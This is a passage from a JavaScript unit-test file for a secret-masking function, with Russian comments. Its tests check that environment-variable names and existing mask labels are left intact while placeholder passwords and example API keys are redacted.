    expect(out).toContain(`"password":"${SECRET_MASK}"`);
  });
});

describe('key: an environment variable NAME is a name, not a secret pair', () => {
  it('UPPER_SNAKE words under the exact name `key` stay in every pair form', () => {
    for (const text of [
      '{"key": "QA_DB_PASSWORD", "value": ""}',
      '{"key":"PATH"}',
      '{"key":"NODE_OPTIONS_V2"}',
      'key: "ANTHROPIC_API_KEY"',
      'key=GITHUB_TOKEN',
    ]) {
      expect(maskSecretsInText(text)).toBe(text);
    }
  });

  it('a value that is not a variable name, or another field, is still masked', () => {
    expect(maskSecretsInText('{"key":"hunter2"}')).toBe(`{"key":"${SECRET_MASK}"}`);
    expect(maskSecretsInText('{"key":"AKIAIOSFODNN7EXAMPLE"}')).not.toContain('AKIAIOSFODNN7');
    expect(maskSecretsInText('{"key":"X7K9Q2M4P8R3T6V1W5Y0"}')).not.toContain('X7K9Q2M4');
    expect(maskSecretsInText('{"key":"ABCDEFGHIJKLMNOPQRSTUVWX"}')).not.toContain('ABCDEFGH');
    expect(maskSecretsInText('{"apiKey":"QA_DB_PASSWORD"}')).toBe(`{"apiKey":"${SECRET_MASK}"}`);
    expect(maskSecretsInText('key=hunter2')).toBe(`key=${SECRET_MASK}`);
  });
});

describe('метка маски — уже маска, а не секрет', () => {
  // Кадр помощи «ключ из чата доходит меткой» (англ.): «Here is the key: [КЛЮЧ_1]» —
  // детектор принимал метку за значение пары «key:», панель перемаскировала её в
  // [КЛЮЧ_2], журнал ядра — в «••••••», и модель метки не видела.
  it.each([
    'Here is the key: [КЛЮЧ_1]',
    'token=[КЛЮЧ_3]',
    'password: [ТОКЕН_2.3]',
    'Authorization: Bearer [КЛЮЧ_1]',
    '"apiKey": "[КЛЮЧ_4]"',
    'secret: [КЛЮЧ]',
  ])('%s — остаётся как есть', (text) => {
    expect(maskSecretsInText(text)).toBe(text);
  });

  it('значение в скобках, не похожее на метку, по-прежнему секрет', () => {
    expect(maskSecretsInText(`password: [${j('Hunter2', '!x9')}]`)).not.toContain('Hunter2');
    const key = j('s', 'k-demo-', '7f3a91c2d8e04b65a1');
    expect(maskSecretsInText(`Here is the key: ${key}`)).toBe(`Here is the key: ${SECRET_MASK}`);
  });
});
